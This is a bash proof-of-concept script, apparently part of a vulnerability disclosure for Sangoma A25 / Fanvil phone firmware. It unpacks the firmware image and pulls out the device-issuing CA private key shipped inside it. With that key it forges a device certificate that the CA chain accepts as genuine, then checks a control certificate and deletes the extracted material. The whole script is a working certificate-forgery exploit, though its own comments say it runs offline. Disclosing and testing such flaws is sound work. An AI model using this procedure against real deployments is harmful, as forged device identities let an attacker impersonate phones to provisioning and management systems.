#!/usr/bin/env bash
# B12-22 PoC -- Sangoma A25 2.10.0.6746 (Fanvil ODM platform)
#
# The publicly downloadable firmware ships the private key of the device-issuing CA
# "CN=Fanvil Equipment Issuing (CA)" (RFS1 entry "etc.tar.gz" -> tar member ca/ca.key, gzip magic
# obfuscated as 11 11).  This script extracts key + certificate straight from the firmware image and
# uses the key to mint a "device" certificate that chains to that CA, in the same way as the firmware's own
# certGenerate() routine does on the phone (subject O=Fanvil Technology Co., Ltd / OU=Device).
#
# OFFLINE ONLY: nothing here talks to a phone, an ACS or any vendor server.
#
# usage:  forge_device_cert.sh <path to 2_10_0_6746_A25_firmware.z> <scratch dir>
set -uo pipefail
FW="$1"; WD="$2"
HERE="$(cd "$(dirname "$0")" && pwd)"
export PATH="$HOME/.conda/envs/iotverify/bin:$PATH"
mkdir -p "$WD"; cd "$WD"
echo "== [0] firmware under test"
sha256sum "$FW"
echo
echo "== [1] unpack the PHON01MIMG container (python -I, stdlib only) and locate the CA bundle"
python3 -I "$HERE/unpack_phon01mimg.py" "$FW" "$WD/unpack" \
  | grep -E "rootfs/etc.tar.gz|gunzip|tar ca/|tar defTrustCert/ca.crt"
CA="$WD/unpack/x/etc_tar/ca"
cd "$CA"
echo
echo "== [2] the shipped key is the private half of the shipped CA certificate"
openssl rsa -in ca.key -noout -check
openssl x509 -in ca.crt -noout -subject -issuer -dates
echo "sha256(modulus) of ca.crt public key : $(openssl x509 -in ca.crt -noout -modulus | sha256sum | cut -d' ' -f1)"
echo "sha256(modulus) of ca.key private key: $(openssl rsa  -in ca.key  -noout -modulus 2>/dev/null | sha256sum | cut -d' ' -f1)"
echo
echo "== [3] forge a device certificate signed with the key taken from the firmware"
openssl req -new -newkey rsa:2048 -nodes -keyout forged_device.key -out forged_device.csr -subj "/C=CN/ST=GuangDong/L=ShenZhen/O=Fanvil Technology Co., Ltd/OU=Device/CN=POC-FORGED-DEVICE" 2>/dev/null
printf 'basicConstraints = CA:FALSE\n' > ext.cnf
openssl x509 -req -in forged_device.csr -CA ca.crt -CAkey ca.key -set_serial 0x000102030405 -days 365 \
  -extfile ext.cnf -out forged_device.pem 2>&1 | grep -E "subject=|Getting CA Private Key"
openssl x509 -in forged_device.pem -noout -subject -issuer -serial
echo
echo "== [4] a relying party that trusts the CA certificate verifies the forged certificate as genuine"
openssl verify -CAfile ca.crt forged_device.pem; echo "rc=$?"
echo
echo "== [5] control: a certificate signed by an unrelated key is rejected"
openssl req -x509 -newkey rsa:2048 -nodes -keyout other.key -out other.crt -days 1 -subj "/CN=POC unrelated CA" >/dev/null 2>&1
openssl x509 -req -in forged_device.csr -CA other.crt -CAkey other.key -set_serial 7 -days 365 -extfile ext.cnf -out control.pem >/dev/null 2>&1 </dev/null
openssl verify -CAfile ca.crt control.pem; echo "rc=$?"
echo
echo "== cleanup: key material extracted from the firmware is removed"
cd "$WD" && rm -rf "$WD/unpack/x" forged_device.key forged_device.pem control.pem other.key other.crt
echo "removed"
